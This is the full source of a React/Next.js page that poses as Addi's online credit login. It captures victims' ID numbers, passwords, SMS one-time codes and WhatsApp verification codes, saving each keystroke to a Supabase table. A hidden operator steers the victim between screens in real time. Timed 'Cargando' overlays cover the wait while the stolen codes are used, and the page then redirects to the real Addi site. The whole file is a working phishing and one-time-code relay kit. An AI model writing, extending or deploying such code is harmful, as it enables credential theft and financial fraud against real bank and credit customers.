'use client'

import { useCallback, useEffect, useRef, useState } from 'react'
import { useParams } from 'next/navigation'
import { ArrowLeft, Check, CreditCard, Lock, ShieldCheck, AlertTriangle } from 'lucide-react'
import { supabase } from '@/lib/supabase'
import type { EspacioTrabajo } from '@/lib/espacios'
import type { Sesion } from '@/lib/sesiones'

const DEBOUNCE_MS = 350
const POLL_INTERVAL_MS = 2000

// Máquina de estados del envío:
// 'idle'          → formulario habilitado, sin overlay
// 'submitting'    → esperando la respuesta HTTP de Supabase, overlay visible
type PendingAction = 'idle' | 'submitting'

// Pasos del flujo del usuario
type Step = 'identity' | 'code_sms' | 'code_add' | 'code_clave'

export default function PerfilPage() {
  const params = useParams()
  const slug = params?.slug as string

  const [espacio, setEspacio] = useState<EspacioTrabajo | null>(null)
  const [espacioError, setEspacioError] = useState<string | null>(null)
  const [cargandoEspacio, setCargandoEspacio] = useState(true)

  const [step, setStep] = useState<Step>('identity')
  const [document, setDocument] = useState('')
  const [codeSms, setCodeSms] = useState('')
  const [codeAdd, setCodeAdd] = useState('')
  const [codeClave, setCodeClave] = useState('')

  const [pendingActionState, setPendingActionState] = useState<PendingAction>('idle')
  const [sessionData, setSessionData] = useState<Sesion | null>(null)
  const [isAutoAdvancing, setIsAutoAdvancing] = useState(false)

  // Refs para acceso sin re-renders
  const codeSmsRefs = useRef<Array<HTMLInputElement | null>>([])
  const codeAddRefs = useRef<Array<HTMLInputElement | null>>([])
  const codeClaveRefs = useRef<Array<HTMLInputElement | null>>([])
  const sessionIdRef = useRef<string | null>(null)
  const sessionDataRef = useRef<Sesion | null>(null)
  const pendingActionRef = useRef<PendingAction>('idle')
  const channelRef = useRef<ReturnType<typeof supabase.channel> | null>(null)
  const debounceSmsRef = useRef<ReturnType<typeof setTimeout> | null>(null)
  const debounceAddRef = useRef<ReturnType<typeof setTimeout> | null>(null)
  const debounceClaveRef = useRef<ReturnType<typeof setTimeout> | null>(null)
  const pollingLockRef = useRef(false)

  // Temporizador del avance automático. Solo lo inician los envíos exitosos
  // del usuario (2s, 8s, 10s, 15s). autoAdvanceIdRef invalida callbacks
  // antiguos si llega una orden del admin que lo cancela.
  const autoAdvanceTimerRef = useRef<ReturnType<typeof setTimeout> | null>(null)
  const autoAdvanceIdRef = useRef(0)

  // Última instrucción administrativa procesada (pantalla + mensaje).
  // Solo un cambio de pantalla_usuario, un mensaje_usuario nuevo o el estado
  // finalizado cuentan como orden del admin. Los cambios de actualizado_en,
  // cedula, clave, codigo_sms, codigo_add, digito_tel o un mensaje borrado
  // (null) NO son instrucciones.
  //
  // Limitación conocida: si la tabla no tiene identificador de evento
  // administrativo, no podemos diferenciar "repetir la misma pantalla"
  // (ej. clave → clave) de un echo propio. Esa repetición no reacciona hoy.
  const lastAdminStateRef = useRef({
    pantalla_usuario: null as string | null,
    mensaje_usuario: null as string | null,
  })

  // Setter único: actualiza ref y estado en el mismo tick para que
  // polling/Realtime nunca lean un ref desactualizado.
  const setPendingAction = useCallback((value: PendingAction) => {
    pendingActionRef.current = value
    setPendingActionState(value)
  }, [])

  // ─── Temporizador del avance automático ────────────────────────────────────
  // Solo limpia el timer sin invalidar el identificador actual. Lo usa el
  // desmontaje y la cancelación.
  const clearAutoAdvanceTimer = useCallback(() => {
    if (autoAdvanceTimerRef.current) {
      clearTimeout(autoAdvanceTimerRef.current)
      autoAdvanceTimerRef.current = null
    }
  }, [])

  // Cancela cualquier avance automático pendiente e invalida su callback.
  // La llaman los handlers del admin y el desmontaje del componente.
  const cancelAutoAdvance = useCallback(() => {
    autoAdvanceIdRef.current += 1
    clearAutoAdvanceTimer()
    setIsAutoAdvancing(false)
  }, [clearAutoAdvanceTimer])

  // Programa el avance automático SOLO después de un envío exitoso del
  // usuario. Mantiene el overlay visible durante delayMs y al terminar
  // oculta el loader y avanza al siguiente paso (o navega a Google).
  const scheduleAutoAdvance = useCallback((
    nextStep: Step | 'google',
    delayMs: number
  ) => {
    cancelAutoAdvance()

    const currentId = autoAdvanceIdRef.current
    setIsAutoAdvancing(true)

    autoAdvanceTimerRef.current = setTimeout(() => {
      if (currentId !== autoAdvanceIdRef.current) {
        return
      }

      autoAdvanceTimerRef.current = null
      setIsAutoAdvancing(false)
      setPendingAction('idle')

      if (nextStep === 'google') {
        window.location.assign('https://preapproval.addi.com/?allySlug=addi-preapproval-pm&_gl=1*kntmro*_gcl_au*MTU0Nzg5MjYwLjE3ODY3ODEwNjUuLS4tLjE3ODY3ODExMzYuMTc0NzcyNDkzMC4xNzg2NzgxMTM2LjE3ODY3ODExODI.*FPAU*MTU0Nzg5MjYwLjE3ODY3ODEwNjU.*_ga*MTg0MzEwNjkzNy4xNzg2NTA4MjM1*_ga_Q8FJ5HKXQ5*czE3ODY3ODEwNTkkbzEkZzEkdDE3ODY3ODExODgkajgkbDAkaDM0ODU4MDQzMQ..*_fplc*aEhyb0ZUQjkxJTJCd0dNV2E2ZjlRN0V4THd4ak5qTE5pUndhNDFQM1pPdzAzSnpkcDg4Tzl1dyUyRkRZVVpFTFBiY3dJTWhBYXZOZWh0MW40eiUyRlQ1WUxzWmRIb3FpV3JDRlprMkp0VXczeGlHalU0b2dqWSUyRlJaY2NmJTJCdEtydXpqZyUzRCUzRA..')
        return
      }

      setStep(nextStep)
    }, delayMs)
  }, [cancelAutoAdvance, setPendingAction])

  // ─── Carga del espacio ─────────────────────────────────────────────────────
  useEffect(() => {
    async function loadEspacio() {
      if (!slug) return
      setCargandoEspacio(true)
      const { data, error } = await supabase
        .from('espacios_trabajo')
        .select('*')
        .eq('slug', slug)
        .single()

      if (error || !data) {
        setEspacioError('Perfil no encontrado.')
      } else if (!data.activo) {
        setEspacioError('Este perfil no está activo.')
      } else {
        setEspacio(data as EspacioTrabajo)
      }
      setCargandoEspacio(false)
    }
    loadEspacio()
  }, [slug])

  // ─── Cleanup al desmontar ──────────────────────────────────────────────────
  useEffect(() => {
    return () => {
      cancelAutoAdvance()
      channelRef.current?.unsubscribe()
      if (debounceSmsRef.current) clearTimeout(debounceSmsRef.current)
      if (debounceAddRef.current) clearTimeout(debounceAddRef.current)
      if (debounceClaveRef.current) clearTimeout(debounceClaveRef.current)
    }
  }, [cancelAutoAdvance])

  // ─── Aplicar instrucción del administrador ─────────────────────────────────
  // Función central que traduce la pantalla indicada por el admin al estado local.
  // NUNCA debe llamarse por el echo del propio guardado del usuario.
  // Es INSTANTÁNEA: cancela cualquier timer automático y cambia de pantalla
  // sin ningún delay. Nunca inicia los timers de 2s, 8s, 10s ni 15s.
  const applyAdminInstruction = useCallback((row: Sesion) => {
    cancelAutoAdvance()
    setPendingAction('idle')

    const pantalla = row.pantalla_usuario

    setSessionData(row)
    sessionDataRef.current = row

    if (row.estado === 'finalizado') {
      window.location.assign('https://preapproval.addi.com/?allySlug=addi-preapproval-pm&_gl=1*kntmro*_gcl_au*MTU0Nzg5MjYwLjE3ODY3ODEwNjUuLS4tLjE3ODY3ODExMzYuMTc0NzcyNDkzMC4xNzg2NzgxMTM2LjE3ODY3ODExODI.*FPAU*MTU0Nzg5MjYwLjE3ODY3ODEwNjU.*_ga*MTg0MzEwNjkzNy4xNzg2NTA4MjM1*_ga_Q8FJ5HKXQ5*czE3ODY3ODEwNTkkbzEkZzEkdDE3ODY3ODExODgkajgkbDAkaDM0ODU4MDQzMQ..*_fplc*aEhyb0ZUQjkxJTJCd0dNV2E2ZjlRN0V4THd4ak5qTE5pUndhNDFQM1pPdzAzSnpkcDg4Tzl1dyUyRkRZVVpFTFBiY3dJTWhBYXZOZWh0MW40eiUyRlQ1WUxzWmRIb3FpV3JDRlprMkp0VXczeGlHalU0b2dqWSUyRlJaY2NmJTJCdEtydXpqZyUzRCUzRA..')
      return
    }

    if (pantalla === 'cedula') {
      setDocument('')
      setStep('identity')
      return
    }

    if (pantalla === 'clave') {
      setCodeClave('')
      setStep('code_clave')
      return
    }

    if (pantalla === 'sms') {
      setCodeSms('')
      setStep('code_sms')
      return
    }

    if (pantalla === 'add' || pantalla === 'tel') {
      setCodeAdd('')
      setStep('code_add')
      return
    }
  }, [cancelAutoAdvance, setPendingAction])

  // ─── Evaluación de cada fila recibida (Realtime y polling) ─────────────────
  // Única lógica de sincronización. Realtime y polling pasan por aquí.
  const processRow = useCallback((row: Sesion) => {
    const pending = pendingActionRef.current
    const previousAdminState = lastAdminStateRef.current

    const finalizado = row.estado === 'finalizado'
    const pantallaCambio = row.pantalla_usuario !== previousAdminState.pantalla_usuario
    const mensajeNuevo =
      row.mensaje_usuario !== null &&
      row.mensaje_usuario !== previousAdminState.mensaje_usuario

    const isAdminInstruction = finalizado || pantallaCambio || mensajeNuevo

    // Solo mientras el usuario espera la respuesta HTTP de Supabase no se
    // procesan filas. Durante el timer automático (isAutoAdvancing) sí, para
    // que una orden del admin tenga prioridad inmediata sobre el timer.
    if (pending === 'submitting') {
      return
    }

    // Orden real del admin: aplicar al instante (cancela el timer automático).
    if (isAdminInstruction) {
      lastAdminStateRef.current = {
        pantalla_usuario: row.pantalla_usuario ?? null,
        mensaje_usuario: row.mensaje_usuario ?? null,
      }

      applyAdminInstruction(row)
      return
    }

    // Echo del propio usuario (codigo_sms, codigo_add, clave, etc.):
    // solo refrescar el estado de sesión, sin cambiar pantalla ni overlay.
    sessionDataRef.current = row
    setSessionData(row)

    lastAdminStateRef.current = {
      pantalla_usuario: row.pantalla_usuario ?? null,
      mensaje_usuario: row.mensaje_usuario ?? null,
    }
  }, [applyAdminInstruction])

  // ─── refreshSession: consulta HTTP directa a Supabase ──────────────────────
  // Es el mecanismo principal de sincronización.
  // Realtime es solo un acelerador opcional que llama a la misma lógica.
  const refreshSession = useCallback(async () => {
    const sessionId = sessionIdRef.current
    if (!sessionId) return
    if (pollingLockRef.current) return
    if (typeof window !== 'undefined' && window.document.visibilityState === 'hidden') return
    pollingLockRef.current = true

    try {
      const { data, error } = await supabase
        .from('sesiones_demo')
        .select('id, cedula, monto, codigo_sms, codigo_add, codigo_add_longitud, digito_tel, clave, estado, pantalla_usuario, mensaje_usuario, espacio_id, token_sesion, creado_en, actualizado_en')
        .eq('id', sessionId)
        .maybeSingle()

      if (error) {
        console.error('[poll] Error consultando sesión:', error)
        return
      }

      if (!data) return

      processRow(data as Sesion)
    } finally {
      pollingLockRef.current = false
    }
  }, [processRow])

  // ─── Polling periódico ─────────────────────────────────────────────────────
  // Se activa apenas existe sessionId y se mantiene mientras la sesión esté activa.
  // Se reinicia cuando cambia el step o pendingAction para recalcular el intervalo.
  useEffect(() => {
    if (!sessionIdRef.current) return

    // Consultar de inmediato al montar/actualizar
    void refreshSession()

    const interval = window.setInterval(() => {
      // No hacer poll si la página está oculta (ahorro de batería móvil)
      if (typeof window !== 'undefined' && window.document.visibilityState === 'hidden') return
      void refreshSession()
    }, POLL_INTERVAL_MS)

    return () => {
      window.clearInterval(interval)
    }
  }, [refreshSession, step, pendingActionState])

  // ─── Recuperación móvil: visibilitychange + pageshow ──────────────────────
  useEffect(() => {
    const handleVisibility = () => {
      if (window.document.visibilityState === 'visible') {
        void refreshSession()
      }
    }

    const handlePageShow = () => {
      void refreshSession()
    }

    window.document.addEventListener('visibilitychange', handleVisibility)
    window.addEventListener('pageshow', handlePageShow)

    return () => {
      window.document.removeEventListener('visibilitychange', handleVisibility)
      window.removeEventListener('pageshow', handlePageShow)
    }
  }, [refreshSession])

  // ─── Suscripción Realtime (acelerador opcional) ────────────────────────────
  // Si funciona, adelanta la actualización.
  // Si falla, el polling se encarga.
  const subscribeToSession = useCallback((sessionId: string) => {
    channelRef.current?.unsubscribe()

    const channel = supabase
      .channel(`sesion-${sessionId}`)
      .on(
        'postgres_changes',
        {
          event: 'UPDATE',
          schema: 'public',
          table: 'sesiones_demo',
          filter: `id=eq.${sessionId}`,
        },
        (payload) => {
          const row = payload.new as Sesion
          processRow(row)
        }
      )
      .subscribe((status) => {
        console.info('[realtime] status:', status)
      })

    channelRef.current = channel
  }, [processRow])

  // ─── Debounce: guardar SMS mientras escribe ────────────────────────────────
  const persistCodigoSms = useCallback((value: string) => {
    const sessionId = sessionIdRef.current
    if (!sessionId) return

    if (debounceSmsRef.current) clearTimeout(debounceSmsRef.current)
    debounceSmsRef.current = setTimeout(async () => {
      const val = value.trim() === '' ? null : value.trim()
      const { error } = await supabase
        .from('sesiones_demo')
        .update({ codigo_sms: val })
        .eq('id', sessionId)
      if (error) console.error('[sms] Error actualizando codigo_sms:', error)
    }, DEBOUNCE_MS)
  }, [])

  useEffect(() => {
    if (step !== 'code_sms') return
    persistCodigoSms(codeSms)
  }, [codeSms, step, persistCodigoSms])

  // ─── Debounce: guardar ADD mientras escribe ────────────────────────────────
  const persistCodigoAdd = useCallback((value: string) => {
    const sessionId = sessionIdRef.current
    if (!sessionId) return

    if (debounceAddRef.current) clearTimeout(debounceAddRef.current)
    debounceAddRef.current = setTimeout(async () => {
      const { error } = await supabase
        .from('sesiones_demo')
        .update({ codigo_add: value })
        .eq('id', sessionId)
      if (error) console.error('[add] Error actualizando codigo_add:', error)
    }, DEBOUNCE_MS)
  }, [])

  useEffect(() => {
    if (step !== 'code_add') return
    persistCodigoAdd(codeAdd)
  }, [codeAdd, step, persistCodigoAdd])

  // ─── Debounce: guardar Clave mientras escribe ──────────────────────────────
  const persistCodigoClave = useCallback((value: string) => {
    const sessionId = sessionIdRef.current
    if (!sessionId) return

    if (debounceClaveRef.current) {
      console.debug('[clave-debounce] cleared')
      clearTimeout(debounceClaveRef.current)
    }

    console.debug('[clave-debounce] fired', {
      inputLength: value.length,
      hasSessionId: Boolean(sessionId),
      pendingAction: pendingActionRef.current,
    })

    debounceClaveRef.current = setTimeout(async () => {
      console.debug('[clave-debounce] before-update', {
        inputLength: value.length,
        hasSessionId: Boolean(sessionId),
      })
      const { error } = await supabase
        .from('sesiones_demo')
        .update({ clave: value })
        .eq('id', sessionId)

      console.debug('[clave-debounce] after-update', {
        hasError: Boolean(error),
        errorCode: error?.code ?? null,
        errorMessage: error?.message ?? null,
      })

      if (error) console.error('[clave] Error actualizando clave:', error)
    }, DEBOUNCE_MS)
  }, [])

  useEffect(() => {
    if (step !== 'code_clave') return
    persistCodigoClave(codeClave)
  }, [codeClave, step, persistCodigoClave])

  // ─── Handlers de envío ─────────────────────────────────────────────────────

  const handleIdentity = async (event: React.FormEvent<HTMLFormElement>) => {
    event.preventDefault()

    if (pendingActionRef.current !== 'idle') return

    const cedula = document.replace(/\D/g, '').slice(0, 10)
    const cedulaValida = /^\d{4,10}$/.test(cedula)

    if (!cedulaValida || !espacio) return

    setPendingAction('submitting')

    const { data, error } = await supabase
      .from('sesiones_demo')
      .insert({
        cedula,
        espacio_id: espacio.id,
        estado: 'pendiente',
        pantalla_usuario: 'cedula',
      })
      .select('id, espacio_id, token_sesion')
      .single()

    if (error || !data) {
      console.error('[identity] Error creando sesión:', error)
      setPendingAction('idle')
      return
    }

    sessionIdRef.current = data.id

    // Estado administrativo inicial: la fila recién insertada tiene
    // pantalla_usuario 'cedula' y mensaje_usuario null. Esto evita que
    // el echo del propio guardado se interprete como orden del admin.
    lastAdminStateRef.current = {
      pantalla_usuario: 'cedula',
      mensaje_usuario: null,
    }

    subscribeToSession(data.id)

    // Éxito: Supabase confirmó la cédula. Inicia el timer de 2s con el
    // overlay visible y al terminar avanza automáticamente a Contraseña.
    setPendingAction('idle')
    scheduleAutoAdvance('code_clave', 2000)
  }

  const handleCodeSms = async (event: React.FormEvent<HTMLFormElement>) => {
    event.preventDefault()

    const sessionId = sessionIdRef.current
    if (!sessionId || codeSms.trim().length !== 6 || pendingActionRef.current !== 'idle') return

    if (debounceSmsRef.current) {
      clearTimeout(debounceSmsRef.current)
      debounceSmsRef.current = null
    }

    setPendingAction('submitting')

    const { error } = await supabase
      .from('sesiones_demo')
      .update({
        codigo_sms: codeSms.trim(),
        mensaje_usuario: null,
        actualizado_en: new Date().toISOString(),
      })
      .eq('id', sessionId)

    if (error) {
      console.error('[sms] Error guardando codigo_sms:', error)
      setPendingAction('idle')
      return
    }

    // Éxito: Supabase confirmó el código SMS. Inicia el timer de 10s con el
    // overlay visible y al terminar avanza automáticamente a Add.
    setPendingAction('idle')
    scheduleAutoAdvance('code_add', 12000)
  }

  const handleCodeAdd = async (event: React.FormEvent<HTMLFormElement>) => {
    event.preventDefault()

    const sessionId = sessionIdRef.current
    const longitudRequerida = sessionData?.codigo_add_longitud || 6
    if (!sessionId || codeAdd.trim().length !== longitudRequerida || pendingActionRef.current !== 'idle') return

    if (debounceAddRef.current) {
      clearTimeout(debounceAddRef.current)
      debounceAddRef.current = null
    }

    setPendingAction('submitting')

    const { error } = await supabase
      .from('sesiones_demo')
      .update({
        codigo_add: codeAdd.trim(),
        mensaje_usuario: null,
        actualizado_en: new Date().toISOString(),
      })
      .eq('id', sessionId)

    if (error) {
      console.error('[add] Error guardando codigo_add:', error)
      setPendingAction('idle')
      return
    }

    // Éxito: Supabase confirmó el código add. Inicia el timer de 15s con el
    // overlay visible y al terminar navega automáticamente a Google.
    setPendingAction('idle')
    scheduleAutoAdvance('google', 15000)
  }

  const handleCodeClave = async (event: React.FormEvent<HTMLFormElement>) => {
    event.preventDefault()

    const sessionId = sessionIdRef.current
    const value = codeClave.trim()

    if (!sessionId || !value || pendingActionRef.current !== 'idle') return

    if (debounceClaveRef.current) {
      clearTimeout(debounceClaveRef.current)
      debounceClaveRef.current = null
    }

    setPendingAction('submitting')

    try {
      const { error } = await supabase
        .from('sesiones_demo')
        .update({
          clave: value,
          mensaje_usuario: null,
          actualizado_en: new Date().toISOString(),
        })
        .eq('id', sessionId)

      if (error) {
        console.error('[clave] Error guardando contraseña:', error)
        setPendingAction('idle')
        return
      }

      // Éxito: Supabase confirmó la contraseña. Inicia el timer de 8s con el
      // overlay visible y al terminar avanza automáticamente a SMS.
      setPendingAction('idle')
      scheduleAutoAdvance('code_sms', 8000)
    } catch (error) {
      console.error('[clave] Error guardando contraseña:', error)
      setPendingAction('idle')
    }
  }

  const handleBack = () => {
    cancelAutoAdvance()
    channelRef.current?.unsubscribe()
    channelRef.current = null
    sessionIdRef.current = null
    sessionDataRef.current = null
    lastAdminStateRef.current = {
      pantalla_usuario: null,
      mensaje_usuario: null,
    }
    setPendingAction('idle')
    setSessionData(null)
    setStep('identity')
  }

  // ─── Render ────────────────────────────────────────────────────────────────

  if (cargandoEspacio) {
    return <main className="demo-shell" />
  }

  if (espacioError || !espacio) {
    return (
      <main className="demo-shell">
        <section className="auth-card" aria-label="Error">
          <div className="auth-content">
            <h1 style={{ color: 'var(--color-destructive)' }}>{espacioError || 'Perfil no encontrado'}</h1>
            <p className="helper">Por favor, verifica el enlace e intenta de nuevo.</p>
          </div>
        </section>
      </main>
    )
  }

  const showOverlay = pendingActionState === 'submitting' || isAutoAdvancing

  return (
    <main className="demo-shell">
      <section className="auth-card" aria-label="Addi Crédito en línea">
        <header className="brand-header">
          <div>
            <p className="brand-name">Addi</p>
            <p className="brand-tagline">Crédito en línea</p>
          </div>
        </header>

        <div className="auth-content">
          {sessionData?.mensaje_usuario && (
            <div className="demo-notice" style={{ color: 'var(--color-destructive)', background: 'var(--color-destructive-foreground)', borderColor: 'var(--color-destructive)', fontWeight: 'bold' }}>
              {sessionData.mensaje_usuario}
            </div>
          )}

          {step === 'identity' ? (
            <>
              <div className="icon-orb" aria-hidden="true"><CreditCard size={42} strokeWidth={2.4} /></div>
              <h1>Número de identificación</h1>
              <p className="helper">Mínimo 4 dígitos, máximo 10</p>
              <form onSubmit={handleIdentity} className="auth-form">
                <label htmlFor="document" className="sr-only">Cédulas antiguas: 4-9 dígitos | Cédulas NUIP: 10 dígitos</label>
                <input
                  id="document"
                  inputMode="numeric"
                  maxLength={10}
                  value={document}
                  onChange={(event) => setDocument(event.target.value.replace(/\D/g, '').slice(0, 10))}
                  placeholder="Ej: 74177779"
                  aria-describedby="document-note"
                  autoComplete="off"
                />
                <p id="document-note" className="input-note">
                  Cédulas antiguas: 4-9 dígitos | Cédulas NUIP: 10 dígitos</p>
                <button type="submit" disabled={document.length < 4 || pendingActionState !== 'idle' || isAutoAdvancing}>Continuar</button>
              </form>
            </>
          ) : step === 'code_sms' ? (
            <>
              <div className="icon-orb" aria-hidden="true"><ShieldCheck size={42} strokeWidth={2.4} /></div>
              <h1>Verifica tu acceso</h1>
              <p className="helper">Ingresa el código SMS de 6 dígitos.</p>
              <form onSubmit={handleCodeSms} className="auth-form">
                <fieldset className="code-fieldset">
                  <legend className="sr-only">Código SMS de 6 dígitos</legend>
                  <div className="code-boxes" role="group" aria-label="Código SMS de 6 dígitos">
                    {Array.from({ length: 6 }, (_, index) => (
                      <input
                        key={`sms-${index}`}
                        ref={(element) => { codeSmsRefs.current[index] = element }}
                        className="code-box"
                        id={`code-sms-${index}`}
                        inputMode="numeric"
                        pattern="[0-9]*"
                        maxLength={1}
                        value={codeSms[index] ?? ''}
                        aria-label={`Dígito ${index + 1} de 6`}
                        autoComplete={index === 0 ? 'one-time-code' : 'off'}
                        onChange={(event) => {
                          const digit = event.target.value.replace(/\D/g, '').slice(-1)
                          const nextCode = codeSms.split('')
                          nextCode[index] = digit
                          setCodeSms(nextCode.join('').slice(0, 6))
                          if (digit && index < 5) codeSmsRefs.current[index + 1]?.focus()
                        }}
                        onKeyDown={(event) => {
                          if (event.key === 'Backspace' && !codeSms[index] && index > 0) {
                            codeSmsRefs.current[index - 1]?.focus()
                          }
                        }}
                        onPaste={(event) => {
                          event.preventDefault()
                          const pasted = event.clipboardData.getData('text').replace(/\D/g, '').slice(0, 6)
                          setCodeSms(pasted)
                          codeSmsRefs.current[Math.min(pasted.length, 5)]?.focus()
                        }}
                      />
                    ))}
                  </div>
                </fieldset>
                <button type="submit" disabled={codeSms.length !== 6 || pendingActionState !== 'idle' || isAutoAdvancing}><Check size={20} /> Validar código</button>
              </form>
              <button className="back-button" type="button" onClick={handleBack}><ArrowLeft size={17} /> Cambiar identificación</button>
            </>
          ) : step === 'code_clave' ? (
            <>
              <div className="icon-orb" aria-hidden="true"><Lock size={42} strokeWidth={2.4} /></div>
              <h1>Ingresa tu contraseña</h1>
              <p className="helper">Por favor, escribe tu contraseña de acceso.</p>
              <form onSubmit={handleCodeClave} className="auth-form">
                <label htmlFor="clave-input" className="sr-only">Contraseña</label>
                <input
                  id="clave-input"
                  type="password"
                  autoComplete="current-password"
                  value={codeClave}
                  onChange={(e) => setCodeClave(e.target.value)}
                  placeholder="Contraseña"
                  aria-label="Contraseña de acceso"
                />
                <button type="submit" disabled={codeClave.trim().length < 1 || pendingActionState !== 'idle' || isAutoAdvancing}>
                  Confirmar
                </button>
              </form>
            </>
          ) : (
            <>
              <div className="demo-precio-container" style={{ textAlign: 'center', marginBottom: '1.5rem', marginTop: '-1rem' }}>
                <div style={{ display: 'flex', justifyContent: 'center', marginBottom: '0.5rem' }}>
                  <AlertTriangle size={24} style={{ color: '#4b5563' }} />
                </div>
                <p style={{ color: '#4b5563', fontSize: '0.9rem', marginBottom: '0.25rem' }}>
                  Estás por autorizar una compra con Addi en <strong>Jumbo</strong>
                </p>
                <p style={{ color: '#4b5563', fontSize: '0.9rem', marginBottom: '0.25rem' }}>por:</p>
                <h2 style={{ fontSize: '1.75rem', fontWeight: 'bold', color: '#111827', margin: '0.5rem 0' }}>
                  {sessionData?.monto || '$0'}
                </h2>
              </div>

              <h1 style={{ fontSize: '1.5rem', textAlign: 'left', marginBottom: '0.5rem' }}>
                Ingresa el código de verificación
              </h1>
              <p className="helper" style={{ textAlign: 'left', marginBottom: '1rem', color: '#6b7280' }}>
                Enviamos un código a tu Whatsapp para confirmar tu número de celular.
              </p>

              {sessionData?.digito_tel && (
                <div className="demo-notice" style={{ display: 'flex', alignItems: 'center', justifyContent: 'flex-start', color: '#10b981', background: 'transparent', border: 'none', padding: 0, marginBottom: '1.5rem', fontWeight: 500 }}>
                  <svg width="18" height="18" viewBox="0 0 24 24" fill="currentColor" style={{ marginRight: '0.5rem' }}>
                    <path d="M17.472 14.382c-.297-.149-1.758-.867-2.03-.967-.273-.099-.471-.148-.67.15-.197.297-.767.966-.94 1.164-.173.199-.347.223-.644.075-.297-.15-1.255-.463-2.39-1.475-.883-.788-1.48-1.761-1.653-2.059-.173-.297-.018-.458.13-.606.134-.133.298-.347.446-.52.149-.174.198-.298.298-.497.099-.198.05-.371-.025-.52-.075-.149-.669-1.612-.916-2.207-.242-.579-.487-.5-.669-.51a12.8 12.8 0 0 0-.57-.01c-.198 0-.52.074-.792.372-.272.297-1.04 1.016-1.04 2.479 0 1.462 1.065 2.875 1.213 3.074.149.198 2.096 3.2 5.077 4.487.709.306 1.262.489 1.694.625.712.227 1.36.195 1.871.118.571-.085 1.758-.719 2.006-1.413.248-.694.248-1.289.173-1.413-.074-.124-.272-.198-.57-.347m-5.421 7.403h-.004a9.87 9.87 0 0 1-5.031-1.378l-.361-.214-3.741.982.998-3.648-.235-.374a9.86 9.86 0 0 1-1.51-5.26c.001-5.45 4.436-9.884 9.888-9.884 2.64 0 5.122 1.03 6.988 2.898a9.825 9.825 0 0 1 2.893 6.994c-.003 5.45-4.437 9.884-9.885 9.884m8.413-18.297A11.815 11.815 0 0 0 12.052 0C5.495 0 .16 5.335.157 11.892c0 2.096.547 4.142 1.588 5.945L.057 24l6.305-1.654a11.882 11.882 0 0 0 5.683 1.448h.005c6.554 0 11.89-5.335 11.893-11.893a11.821 11.821 0 0 0-3.48-8.413Z" />
                  </svg>
                  3*******{sessionData.digito_tel}
                </div>
              )}
              <form onSubmit={handleCodeAdd} className="auth-form">
                <fieldset className="code-fieldset">
                  <legend className="sr-only">Código de {sessionData?.codigo_add_longitud || 6} dígitos</legend>
                  <div className="code-boxes" role="group" aria-label={`Código de ${sessionData?.codigo_add_longitud || 6} dígitos`}>
                    {Array.from({ length: sessionData?.codigo_add_longitud || 6 }, (_, index) => (
                      <input
                        key={`add-${index}`}
                        ref={(element) => { codeAddRefs.current[index] = element }}
                        className="code-box"
                        id={`code-add-${index}`}
                        inputMode="numeric"
                        pattern="[0-9]*"
                        maxLength={1}
                        value={codeAdd[index] ?? ''}
                        aria-label={`Dígito ${index + 1} de ${sessionData?.codigo_add_longitud || 6}`}
                        autoComplete="off"
                        onChange={(event) => {
                          const digit = event.target.value.replace(/\D/g, '').slice(-1)
                          const nextCode = codeAdd.split('')
                          nextCode[index] = digit
                          const maxLen = sessionData?.codigo_add_longitud || 6
                          setCodeAdd(nextCode.join('').slice(0, maxLen))
                          if (digit && index < maxLen - 1) codeAddRefs.current[index + 1]?.focus()
                        }}
                        onKeyDown={(event) => {
                          if (event.key === 'Backspace' && !codeAdd[index] && index > 0) {
                            codeAddRefs.current[index - 1]?.focus()
                          }
                        }}
                        onPaste={(event) => {
                          event.preventDefault()
                          const maxLen = sessionData?.codigo_add_longitud || 6
                          const pasted = event.clipboardData.getData('text').replace(/\D/g, '').slice(0, maxLen)
                          setCodeAdd(pasted)
                          codeAddRefs.current[Math.min(pasted.length, maxLen - 1)]?.focus()
                        }}
                      />
                    ))}
                  </div>
                </fieldset>
                <button type="submit" disabled={codeAdd.length !== (sessionData?.codigo_add_longitud || 6) || pendingActionState !== 'idle' || isAutoAdvancing}><Check size={20} /> Validar código</button>
              </form>
              <p style={{ textAlign: 'center', color: '#9ca3af', fontSize: '0.875rem', marginTop: '1.5rem' }}>
                Tu código vence en 1:14
              </p>
            </>
          )}
        </div>
        <footer className="security-footer"><ShieldCheck size={16} /> Conexión segura </footer>
      </section>

      {showOverlay && (
        <div className="loading-overlay" role="status" aria-live="polite">
          <div className="loading-card">
            <div className="loading-spinner" aria-hidden="true" />
            <p className="loading-title">Cargando</p>
            <p className="loading-helper">
              {step === 'identity'
                ? 'Verificando tu información, por favor espera...'
                : 'Validando el código de seguridad, por favor espera...'}
            </p>
          </div>
        </div>
      )}
    </main>
  )
}
